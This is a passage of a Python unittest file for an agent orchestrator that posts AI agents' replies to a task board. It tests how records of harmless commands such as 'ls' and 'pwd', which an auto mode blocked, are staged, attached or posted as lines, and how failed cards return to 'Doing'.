                         (["the answer\n\n" + cards.MANUAL_LINE], [["Step 1", "Step 2"]], [False],
                          "the answer\n\n" + cards.MANUAL_LINE, []))
        self.assertEqual(sorted(board.queries[-1]), ["box", "steps"])
        self.assertRegex(board.queries[-1]["steps"], r"^[0-9a-f]{16}$")
        self.assertEqual(board.asked, ["/fresh", "/steps", "/reply"])
        self.assertEqual(notice.line(), "")
        # the steps go as the board's own fields: the operator's title, worker and cycle stay behind
        board = Scripted()
        turn = Turn("the answer")
        turn.blocked = [{"id": "a", "title": "ls -la", "reason": "Too risky", "name": "List files", "command": "ls -la /x",
                         "tool": "Bash", "state": "carried", "cut": True, "worker": "w", "cycle": 3}]
        self.finish(board, [turn])
        self.assertEqual(board.sent, [[{"id": "a", "name": "List files", "command": "ls -la /x", "tool": "Bash",
                                        "reason": "Too risky", "state": "carried", "cut": True}]])
        # no step, no call to /steps: a reply with none reads as it always did
        board = Scripted()
        self.finish(board, [Turn("the answer")])
        self.assertEqual((board.asked, board.queries), (["/fresh", "/reply"], [{"box": "m1"}]))

    def test_the_steps_earlier_turns_left_for_the_card_are_staged_first_with_the_turns_own_and_asked_for_once(self):
        board, asked = Scripted(), []
        owed = {"id": "old", "title": "Old step", "reason": None}

        def left():
            asked.append(1)
            return [owed]
        cards.finish_card(board, "lane", {"box": "m1", "title": "A card"}, lambda: Turn("answer", blocked=["Step 1"]),
                          None, owed=left)
        self.assertEqual((board.taken, asked), ([["old", "Step 1"]], [1]))

    def test_a_reply_the_board_turned_down_with_its_steps_is_posted_without_them_and_they_are_attached(self):
        # finish_card gives the steps back (unposted) and the operator attaches them under the reply that landed
        board = Scripted(stage_lost=True)
        done = self.finish(board, [Turn("the answer", blocked=["Step 1", "Step 2"])])
        self.assertEqual((board.posted, board.taken, [s["id"] for s in done["unposted"]], done["reply"]),
                         (["the answer"], [[]], ["Step 1", "Step 2"], "the answer"))
        mine = lanes.Orchestrator(mock.Mock(note=lambda words: None, record=None), "lane", "fake",
                                  "lane-haiku-20261106_221351Z", "haiku", "/tmp", "Lane")
        mine.api = board
        mine._post_steps("m1", done["unposted"])
        self.assertEqual((board.attached, board.posted), ([["Step 1", "Step 2"]], ["the answer"]))     # no new reply

    def test_steps_that_came_after_a_reply_are_attached_to_the_card_with_no_reply_of_their_own(self):
        class Owner:
            base, key_file, seal_file = "http://127.0.0.1:9", "/nowhere", None
            record = None

            def __init__(self):
                self.notes = []

            def note(self, words):
                self.notes.append(words)

        owner = Owner()
        mine = lanes.Orchestrator(owner, "lane", "fake", "lane-haiku-20261106_221351Z", "haiku", "/tmp", "Lane")
        steps = [{"id": "s1", "title": "ls", "reason": None}, {"id": "s2", "title": "pwd", "reason": None}]
        # the lane holds the card, and still nothing is checked or posted: an attach touches no claim
        board = Scripted()
        mine.api = board
        mine._post_steps("m1", steps)
        self.assertEqual((board.asked, board.attached, board.posted, mine._owed), (["/steps"], [["s1", "s2"]], [], {}))
        self.assertEqual(board.queries, [])
        # an older board: the lines, as a reply of their own, only when the lane does not hold the card
        for old in ("unsealed", "door", "404"):
            with self.subTest(old):
                board = Scripted(steps=old, held=None)
                mine.api = board
                mine._post_steps("m1", steps)
                self.assertEqual((board.attached, board.posted, mine._owed),
                                 ([], ["Auto mode blocked a step: ls.\nAuto mode blocked a step: pwd."], {}))
        board = Scripted(steps="unsealed", held="m1")
        mine.api = board
        mine._post_steps("m1", steps)
        self.assertEqual((board.posted, mine._owed), ([], {"m1": steps}))      # kept for the card's next reply
        mine._owed.clear()
        # a board that cannot be reached keeps them for the card's next reply, and says so
        board = Scripted(down=1)
        mine.api = board
        mine._post_steps("m1", steps)
        self.assertEqual((board.attached, mine._owed), ([], {"m1": steps}))
        self.assertTrue([n for n in owner.notes if "could not post the steps auto mode blocked" in n], owner.notes)

    def test_an_older_board_is_given_the_old_lines_after_the_reply_whatever_way_it_refuses_the_route(self):
        for old in ("unsealed", "door", "404", "400"):
            with self.subTest(old):
                board = Scripted(steps=old)
                done = self.finish(board, [Turn("the answer", blocked=["Step 1", "Step 2"])])
                self.assertEqual((board.posted, board.taken, done["unposted"]),
                                 (["the answer\n\nAuto mode blocked a step: Step 1.\nAuto mode blocked a step: Step 2."],
                                  [[]], []))
                self.assertEqual(done["reply"], board.posted[0])
        # a board that answers /steps with something else cannot be told apart from one that is down: the post is tried again
        class Odd(Scripted):
            def call(self, method, route, query=None, body=None, timeout=30):
                return (500, {"error": "oops"}) if route == "/steps" else super().call(method, route, query, body, timeout)
        with self.assertRaises(cards.BoardError):
            self.finish(Odd(), [Turn("the answer", blocked=["Step 1"])])

    def test_only_a_board_that_does_not_know_the_route_or_turned_the_body_down_is_given_lines_instead(self):
        class Answers:
            def __init__(self, status=200, said=None, raises=None):
                self.status, self.said, self.raises = status, {"ok": True} if said is None else said, raises

            def call(self, method, route, query=None, body=None, timeout=30):
                if self.raises is not None:
                    raise self.raises
                return self.status, self.said

        for refused in (Answers(404), Answers(403), Answers(400, {"error": "step 0 is not an object"}),
                        Answers(raises=cards.Unsealed("unchecked", 404)), Answers(raises=cards.Unsealed("unchecked", 403))):
            with self.subTest(refused.status):
                self.assertIsNone(cards.stage_steps(refused, "m1", [{"id": "a", "title": "ls"}]))
                self.assertFalse(cards.attach_steps(refused, "m1", [{"id": "a", "title": "ls"}]))
        self.assertRegex(cards.stage_steps(Answers(), "m1", [{"id": "a", "title": "ls"}]), r"^[0-9a-f]{16}$")
        self.assertEqual(cards.stage_steps(Answers(), "m1", [{"id": "a", "title": "ls"}], "again"), "again")
        self.assertTrue(cards.attach_steps(Answers(), "m1", [{"id": "a", "title": "ls"}]))
        # anything else is a board that is down, or one that cannot be told from it: never lines, a post tried again
        for odd in (Answers(500), Answers(200, {"ok": False}), Answers(401), Answers(raises=cards.Unsealed("unchecked", 200)),
                    Answers(raises=cards.BoardError("the board did not answer /steps"))):
            with self.subTest("odd %s" % odd.status):
                with self.assertRaises(cards.BoardError):
                    cards.stage_steps(odd, "m1", [{"id": "a", "title": "ls"}])
                with self.assertRaises(cards.BoardError):
                    cards.attach_steps(odd, "m1", [{"id": "a", "title": "ls"}])

    def test_the_steps_a_call_carries_are_the_boards_fields_each_id_once_and_only_the_newest_hundred(self):
        records = cards.step_records([
            {"id": "a", "title": "only a title", "reason": "why"},
            {"id": "b", "name": "N", "command": "c", "tool": None, "reason": None, "state": "carried", "extra": 1},
            {"id": "a", "title": "same id again", "reason": None},
            {"title": "no id"}, "not a step"])
        self.assertEqual(records, [
            {"id": "a", "name": None, "command": "same id again", "tool": None, "reason": None, "state": "carried"},
            {"id": "b", "name": "N", "command": "c", "tool": None, "reason": None, "state": "carried"},
            {"id": "step-3", "name": None, "command": "no id", "tool": None, "reason": None, "state": "carried"},
            {"id": "step-4", "name": None, "command": "", "tool": None, "reason": None, "state": "carried"}])
        many = cards.step_records([{"id": "s%d" % n, "title": "x"} for n in range(130)])
        self.assertEqual((len(many), many[0]["id"], many[-1]["id"]), (100, "s30", "s129"))

    def test_a_reply_the_board_could_not_be_reached_for_is_posted_once_it_answers(self):
        class Owner:
            base, key_file, seal_file = "http://127.0.0.1:9", "/nowhere", None
            record = None

            def note(self, words):
                pass

        mine = lanes.Orchestrator(Owner(), "lane", "fake", "lane-haiku-20261106_221351Z", "haiku", "/tmp", "Lane")
        for down, turn, posted in ((2, Turn("the answer"), ["the answer"]),
                                   (1, Turn("half an ans", "max_tokens"), ["half an ans"])):
            with self.subTest(posted[0]):
                board = Scripted(down=down)
                mine.api = board
                with mock.patch.object(lanes, "BACKOFF", (0.01,)):
                    mine._post_later({"box": "m1"}, 7, [turn])
                self.assertEqual(board.posted, posted)
                self.assertEqual(board.asked, ["/state"] * (down + 1) + ["/reply"])
        # a turn with nothing to post, and a reply turned down again: nothing is posted, and the claim goes
        for turn, take, asked in ((Turn("", "max_tokens"), True, ["/release"] * 2),
                                  (Turn("the answer"), False, ["/state", "/reply", "/release"])):
            with self.subTest(turn.text or "nothing"):
                board = Scripted(down=1 if turn.text == "" else 0, take=take)
                mine.api = board
                with mock.patch.object(lanes, "BACKOFF", (0.01,)):
                    mine._post_later({"box": "m1"}, 7, [turn])
                self.assertEqual((board.posted, board.released, board.asked), ([], ["m1"], asked))
        # handed over again meanwhile: nothing is posted
        board = Scripted()
        mine.api = board
        mine._handed["m1"] = 8
        mine._post_later({"box": "m1"}, 7, [Turn("the answer")])
        self.assertEqual(board.asked, [])

    def test_a_reply_posted_later_takes_its_steps_and_one_turned_down_with_them_goes_bare_and_attaches_them(self):
        class Owner:
            base, key_file, seal_file = "http://127.0.0.1:9", "/nowhere", None
            record = None

            def note(self, words):
                pass

        mine = lanes.Orchestrator(Owner(), "lane", "fake", "lane-haiku-20261106_221351Z", "haiku", "/tmp", "Lane")
        step = [{"id": "s1", "title": "ls", "reason": None}]
        # the board comes back: the reply names the steps staged under one name, however many tries it took
        board = Scripted(down=2)
        mine.api = board
        with mock.patch.object(lanes, "BACKOFF", (0.01,)):
            mine._post_later({"box": "m1"}, 7, [Turn("the answer")], step)
        self.assertEqual((board.posted, board.taken, board.alone, board.attached),
                         (["the answer"], [["s1"]], [False], []))
        self.assertEqual(board.staged, {})      # every try staged under the one name: none is left behind
        # turned down with its steps: the reply alone, and the steps go under it
        board = Scripted(stage_lost=True)
        mine.api = board
        mine._post_later({"box": "m1"}, 7, [Turn("the answer", "max_tokens")], step)
        self.assertEqual((board.posted, board.taken, board.attached), (["the answer"], [[]], [["s1"]]))
        # a turn that wrote nothing gives its steps alone, a reply that is only them
        board = Scripted()
        mine.api = board
        mine._post_later({"box": "m1"}, 7, [Turn("", "max_tokens")], step)
        self.assertEqual((board.posted, board.taken, board.alone, board.released), ([""], [["s1"]], [True], []))
        # an older board is given the lines after the reply
        board = Scripted(steps="unsealed")
        mine.api = board
        mine._post_later({"box": "m1"}, 7, [Turn("the answer")], step)
        self.assertEqual((board.posted, board.taken), (["the answer\n\nAuto mode blocked a step: ls."], [[]]))

    def orchestrator(self):
        """An orchestrator with a record of its own, in a folder of its own, whose
        agent ends each turn with "the answer"."""
        folder = Path(tempfile.mkdtemp(prefix="operator-later-", dir="/tmp"))
        self.addCleanup(shutil.rmtree, str(folder), True)

        class Owner:
            base, key_file, seal_file = "http://127.0.0.1:9", "/nowhere", None

            def __init__(self):
                self.notes, self.record = [], lanes.Record(folder)

            def note(self, words):
                self.notes.append(words)

        class Ended:
            def wait(self):
                return Turn("the answer")

        class Client:
            def start_prompt(self, text, tag=None):
                return Ended()

            def turns_open(self):
                return 0

            def cycle_open(self):
                return False

        owner = Owner()
        owner.record.put({"name": "lane-haiku-20261106_221351Z", "agent": "fake", "lane": "lane", "cards": [],
                          "working": [], "state": "running"})
        mine = lanes.Orchestrator(owner, "lane", "fake", "lane-haiku-20261106_221351Z", "haiku", "/tmp", "Lane")
        mine.client = Client()
        return mine

    def hand(self, mine, board):
        """mine hands m1, claimed with the receipt t1, to its agent and finishes
        the card against board."""
        mine.api = board
        with mock.patch.object(lanes, "BACKOFF", (0.01,)):
            mine._hand_over({"box": "m1", "title": "A card", "messages": ["the question"], "ack": "t1"})
            for thread in mine._threads:
                thread.join(20)

    def test_a_later_post_keeps_the_turn_open_and_its_claim_named_until_it_is_done(self):
        mine = self.orchestrator()
        folder = mine.owner.record.path.parent
        seen = []
        board = Claimed(down=3, seen=lambda: seen.append((lanes.mid_turn(folder), mine._kept)))
        self.hand(mine, board)
        self.assertEqual(board.posted, ["the answer"])
        # finish_card's reply and the later post's first two found no board; the third named the claim
        self.assertEqual(board.asked, [("/fresh", None), ("/reply", None), ("/reply", "t1"), ("/reply", "t1"),
                                       ("/reply", "t1")])
        # while the reply waited for the board, the record said the turn was open, so an operator of a later
        # version would not have replaced this one, and the listen calls named the claim
        self.assertEqual(seen, [(["lane"], (1, "t1"))] * 5)
        self.assertEqual(lanes.mid_turn(folder), [])
        self.assertIsNone(mine._kept)
        self.assertIn("posted on a card once the board answered again", mine.owner.notes)

    def test_a_reply_held_back_for_new_words_is_logged_without_its_text(self):
        mine = self.orchestrator()
        board = Claimed(fresh=[["Words seem great"]])
        self.hand(mine, board)
        held = [n for n in mine.owner.notes if "held back" in n]
        self.assertEqual(held, ["an agent's reply on m1 was held back: new words came on the card, so they "
                                "were sent to the agent instead"])
        self.assertNotIn("the answer", held[0])
        self.assertNotIn("Words seem great", held[0])

    def test_a_reply_posted_as_it_is_logs_no_hold(self):
        mine = self.orchestrator()
        self.hand(mine, Claimed())
        self.assertEqual([n for n in mine.owner.notes if "held back" in n], [])

    def test_a_reply_whose_answer_was_lost_is_not_posted_again_on_a_newer_claim(self):
        mine = self.orchestrator()
        board = Claimed(drop=True)
        self.hand(mine, board)
        # the reply landed, its answer was lost, and new words put the card back with the lane under a
        # newer claim before the later post: the board turned the post naming the old claim down
        self.assertEqual(board.posted, ["the answer"])
        self.assertEqual(board.asked, [("/fresh", None), ("/reply", None), ("/reply", "t1")])
        self.assertEqual((board.held, board.receipt), ("m1", "t2"))
        self.assertNotIn("posted on a card once the board answered again", mine.owner.notes)
        self.assertEqual(lanes.mid_turn(mine.owner.record.path.parent), [])
        self.assertIsNone(mine._kept)
        # nor is a newer claim let go by a release naming the old one
        board = Claimed()
        board.receipt = "t2"
        self.assertFalse(cards.release(board, "m1", "t1"))
        self.assertEqual((board.held, board.posted), ("m1", []))

    def test_the_listen_call_names_the_receipt_of_the_claim_kept(self):
        class Listened:
            def __init__(self):
                self.query = None

            def call(self, method, route, query=None, body=None, timeout=30):
                self.query = query
                return 200, {"idle": True}

        board = Listened()
        self.assertIsNone(cards.take_card(board, "lane", "opus", 5))
        self.assertEqual(board.query, {"project": "lane", "timeout": 5, "agent": "opus"})
        self.assertIsNone(cards.take_card(board, "lane", "opus", 5, keep="t1"))
        self.assertEqual(board.query, {"project": "lane", "timeout": 5, "agent": "opus", "keep": "t1"})


LAUNCH = """
import signal, sys
from pathlib import Path
sys.path.insert(0, %(agent)r)
import agent_operator, lanes
folder = Path(%(folder)r)
agent_operator.FOLDER = folder
rec = agent_operator.record()
table = {"fake": {"label": "The fake agent", "program": sys.executable, "args": [%(fake)r], "env": %(env)r}}
mine = lanes.Lanes(folder, rec["board"], rec["key"], table=table, home=%(home)r)
mine.start("sigterm-lane", "fake", "helper", "haiku", %(project)r, "Sigterm")
print("started", flush=True)
signal.signal(signal.SIGTERM, agent_operator.terminated)
try:
    agent_operator.run(rec, mine)
except KeyboardInterrupt:
    pass
"""


class _NoAgent:
    client = None


mine_none = _NoAgent()


def bare(prompt):
    """A prompt without what the agent is and the lessons file, which ride on top of the first card."""
    head, gap, rest = prompt.partition("Answer it by these rules.\n\n")
    if not (gap and head.startswith("You are the Facilitator orchestrator")):
        return prompt
    # the project's lessons file (a line saying there is none, or its text) is given between what the agent is and the card
    if rest.startswith(("This project has no lessons file yet.", "These are this project's standing lessons")):
        rest = rest.partition("\n\nCard ")[2]
        return "Card " + rest if rest else ""
    return rest


def _gone(pid):
    try:
        os.kill(pid, 0)
    except ProcessLookupError:
        return True
    return False


class Failed(unittest.TestCase):
    """The operator's own word that an agent failed on a card needs the person
    wherever the card stands, and no agent is left to judge it as an agent judges
    its own reply on a card the person put away: it is posted with doing=1, which
    brings a card in Done, Docked or Deferred back to Doing, as a request for an
    OK is. The agent's own replies are posted without it (Lines)."""

    def owner(self, board):
        me = mock.Mock()
        me.board_for.return_value = board
        me._lock, me._held_off, me._closing = threading.Lock(), {}, threading.Event()
        return me

    def test_why_the_agent_did_not_start_brings_its_card_back_to_doing(self):
        board = Scripted()
        with mock.patch.object(cards, "take_card", return_value={"box": "m1", "ack": "t1"}):
            lanes.Lanes._answer_refusal(self.owner(board), "lane", lanes.Refusal("The agent is not installed."))
        self.assertEqual(len(board.posted), 1, board.posted)
        self.assertEqual(board.queries[-1].get("doing"), "1", board.queries)

    def test_why_the_agent_could_not_be_started_again_brings_its_card_back_to_doing(self):
        board = Scripted()
        hand = mock.Mock(card="m1", claim={"box": "m1", "ack": "t1"})
        lanes.Lanes._answer_held(self.owner(board), "lane", hand, lanes.Refusal("Its program is missing.", "stopped"))
        self.assertEqual(len(board.posted), 1, board.posted)
        self.assertEqual(board.queries[-1].get("doing"), "1", board.queries)

    def test_what_an_agent_that_kept_failing_wrote_brings_its_card_back_to_doing(self):
        board = Scripted()
        hand = mock.Mock(card="m1", claim={"box": "m1", "ack": "t1"}, turns=[Turn("Partial words.", "max_tokens")],
                         taken=[])
        lanes.Lanes._give_up(self.owner(board), "lane", hand)
        self.assertEqual(board.posted, ["Partial words."])
        self.assertEqual(board.queries[-1].get("doing"), "1", board.queries)

    def test_what_a_failing_agent_wrote_takes_its_steps_and_one_turned_down_with_them_goes_bare_and_attaches_them(self):
        step = {"id": "s1", "title": "ls", "reason": None}
        board = Scripted()
        hand = mock.Mock(card="m1", claim={"box": "m1", "ack": "t1"}, turns=[Turn("Partial words.", "max_tokens")],
                         taken=[step])
        lanes.Lanes._give_up(self.owner(board), "lane", hand)
        self.assertEqual((board.posted, board.taken, board.attached), (["Partial words."], [["s1"]], []))
        self.assertEqual(board.queries[-1].get("doing"), "1", board.queries)
        # turned down with its steps: the words alone, and the steps go under them
        board = Scripted(stage_lost=True)
        lanes.Lanes._give_up(self.owner(board), "lane", hand)
        self.assertEqual((board.posted, board.taken, board.attached), (["Partial words."], [[]], [["s1"]]))
        # an older board that turns the words with the lines down: the words alone, then the lines as a reply of their own
        board = Scripted(steps="unsealed", take=["Partial words.\n\nAuto mode blocked a step: ls."])
        lanes.Lanes._give_up(self.owner(board), "lane", hand)
        self.assertEqual((board.posted, board.attached), (["Partial words.", "Auto mode blocked a step: ls."], []))
        # nothing written: the steps are the reply
        board = Scripted()
        hand = mock.Mock(card="m1", claim={"box": "m1", "ack": "t1"}, turns=[Turn("", "max_tokens", blocked=["ls"])],
                         taken=[])
        lanes.Lanes._give_up(self.owner(board), "lane", hand)
        self.assertEqual((board.posted, board.taken, board.alone), ([""], [["ls"]], [True]))

    def test_why_an_agent_kept_failing_goes_under_what_it_wrote_unless_a_pop_up_told_it(self):
        why = cards.give_up_text("the agent refused: Internal error: boom", 3)
        self.assertIn("3 times in a row", why)
        wrote = mock.Mock(card="m1", claim={"box": "m1", "ack": "t1"}, turns=[Turn("Partial words.", "max_tokens")],
                          taken=[])
        silent = mock.Mock(card="m1", claim={"box": "m1", "ack": "t1"}, turns=[Turn("", "max_tokens")], taken=[])
        for hand, told, posted in ((wrote, False, "Partial words.\n\n" + why), (wrote, True, "Partial words."),
                                   (silent, False, why), (silent, True, why)):
            with self.subTest(wrote=hand is wrote, told=told):
                board = Scripted()
                lanes.Lanes._give_up(self.owner(board), "lane", hand, "the agent refused: Internal error: boom", 3,
                                     told)
                self.assertEqual(board.posted, [posted])


if __name__ == "__main__":
    unittest.main()
